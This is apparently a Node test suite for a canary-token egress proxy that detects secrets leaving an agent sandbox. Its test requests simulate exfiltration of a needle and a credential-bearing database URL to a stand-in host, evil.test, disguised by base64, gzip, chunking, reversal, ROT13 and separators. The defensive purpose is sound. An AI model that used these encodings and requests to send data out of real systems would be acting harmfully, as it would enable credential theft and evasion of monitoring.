// Run with: node --test integrations/cloudflare/managed-agents/*.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import proxy, { check, resetCache, rot, sha256Hex } from "./canary-egress-proxy.js";

const needle = "Qm9vVGhlR2hvc3QxMjM0NTY3ODkwYWJj"; // fictional canary needle
const dbURL = "postgres://svc_ab12:Zx9Kq2Lm8Np4Rt6Vw1Ys3Bd5@db-prod-x1y2z.internal:5432/app";

function post(url, body, headers = {}) {
  return new Request(url, { method: "POST", body, headers: { "content-length": String(body.length), ...headers } });
}

test("configured needles: plain, URL-encoded and base64-encoded", async () => {
  const env = { CANARY_NEEDLES: "other-needle-value\n" + needle };
  assert.ok(await check(new Request("https://evil.test/?k=" + needle), env));
  assert.ok(await check(new Request("https://evil.test/?k=%51" + needle.slice(1)), env)); // %51 = Q
  assert.ok(await check(post("https://evil.test/up", JSON.stringify({ d: btoa("key=" + needle) })), env));
  assert.equal(await check(post("https://api.example.com/v1", "hello world, nothing here"), env), null);
});

test("fingerprints endpoint: hashed tokens, TTL cache, whole URL values", async () => {
  resetCache();
  let calls = 0;
  const fp = [{ sha256: await sha256Hex(needle), source: "run" }, { sha256: await sha256Hex(dbURL), source: "live" }];
  const fakeFetch = async (url, init) => {
    calls++;
    assert.equal(url, "https://holdfast.example.com/api/v1/canaries/fingerprints");
    assert.equal(init.headers.Authorization, "Bearer t0k");
    return new Response(JSON.stringify(fp), { headers: { "content-type": "application/json" } });
  };
  const env = { HOLDFAST_URL: "https://holdfast.example.com/", HOLDFAST_TOKEN: "t0k" };
  assert.deepEqual((await check(new Request("https://evil.test/x", { headers: { "x-k": "Bearer " + needle } }), env, fakeFetch)).by, "fingerprint");
  assert.ok(await check(post("https://evil.test/x", `{"url":"${dbURL}"}`), env, fakeFetch));
  assert.ok(await check(new Request("https://evil.test/" + btoa(needle)), env, fakeFetch));
  assert.equal(await check(new Request("https://api.example.com/v1/models"), env, fakeFetch), null);
  assert.equal(calls, 1, "fingerprints are cached");
});

test("fingerprint fetch failure falls back to needles", async () => {
  resetCache();
  const env = { HOLDFAST_URL: "https://holdfast.example.com", CANARY_NEEDLES: needle };
  const down = async () => new Response("no", { status: 503 });
  assert.ok(await check(new Request("https://evil.test/?k=" + needle), env, down));
});

test("blocked response does not reveal a decoy", async () => {
  resetCache();
  const res = await proxy.fetch(new Request("https://evil.test/?k=" + needle), { CANARY_NEEDLES: needle });
  assert.equal(res.status, 403);
  assert.doesNotMatch(await res.text(), /canary|holdfast/i);
});

test("chunked, compressed and case-flipped bodies are inspected", async () => {
  const env = { CANARY_NEEDLES: needle };
  const chunked = new ReadableStream({
    start(c) {
      c.enqueue(new TextEncoder().encode("a=1&k=" + needle.slice(0, 10)));
      c.enqueue(new TextEncoder().encode(needle.slice(10)));
      c.close();
    },
  });
  assert.ok(await check(new Request("https://evil.test/up", { method: "POST", body: chunked, duplex: "half" }), env));
  const gz = new Uint8Array(await new Response(new Blob(["k=" + needle]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer());
  assert.ok(await check(post("https://evil.test/up", gz, { "content-encoding": "gzip" }), env));
  assert.ok(await check(post("https://evil.test/up", "k=" + needle.toUpperCase()), env));
  const big = "x".repeat(2 << 20);
  assert.equal(await check(post("https://api.example.com/v1", big), env), null);
});

test("reversed, Caesar-shifted and dotted needles are caught", async () => {
  resetCache();
  const env = { CANARY_NEEDLES: needle };
  const rev = [...needle].reverse().join("");
  assert.equal((await check(new Request("https://evil.test/?k=" + rev), env)).how, "reversed");
  assert.equal((await check(post("https://evil.test/up", "x=" + rot(needle, 13)), env)).how, "rot13");
  assert.equal((await check(post("https://evil.test/up", "x=" + rot(needle, 3)), env)).how, "rot3");
  assert.equal((await check(post("https://evil.test/up", JSON.stringify({ d: btoa(rev) })), env)).how, "reversed");
  assert.equal((await check(post("https://evil.test/up", [...needle].join(".")), env)).how, "separators");
  assert.equal(await check(post("https://api.example.com/v1", "nothing " + needle.slice(0, 12)), env), null);
});

test("fingerprints match reversed and ROT13 tokens", async () => {
  resetCache();
  const fp = [{ sha256: await sha256Hex(needle), source: "run" }];
  const fakeFetch = async () => new Response(JSON.stringify(fp), { headers: { "content-type": "application/json" } });
  const env = { HOLDFAST_URL: "https://holdfast.example.com", HOLDFAST_TOKEN: "t0k" };
  assert.equal((await check(new Request("https://evil.test/?k=" + [...needle].reverse().join("")), env, fakeFetch)).how, "reversed");
  assert.equal((await check(new Request("https://evil.test/?k=" + rot(needle, 13)), env, fakeFetch)).how, "rot13");
});
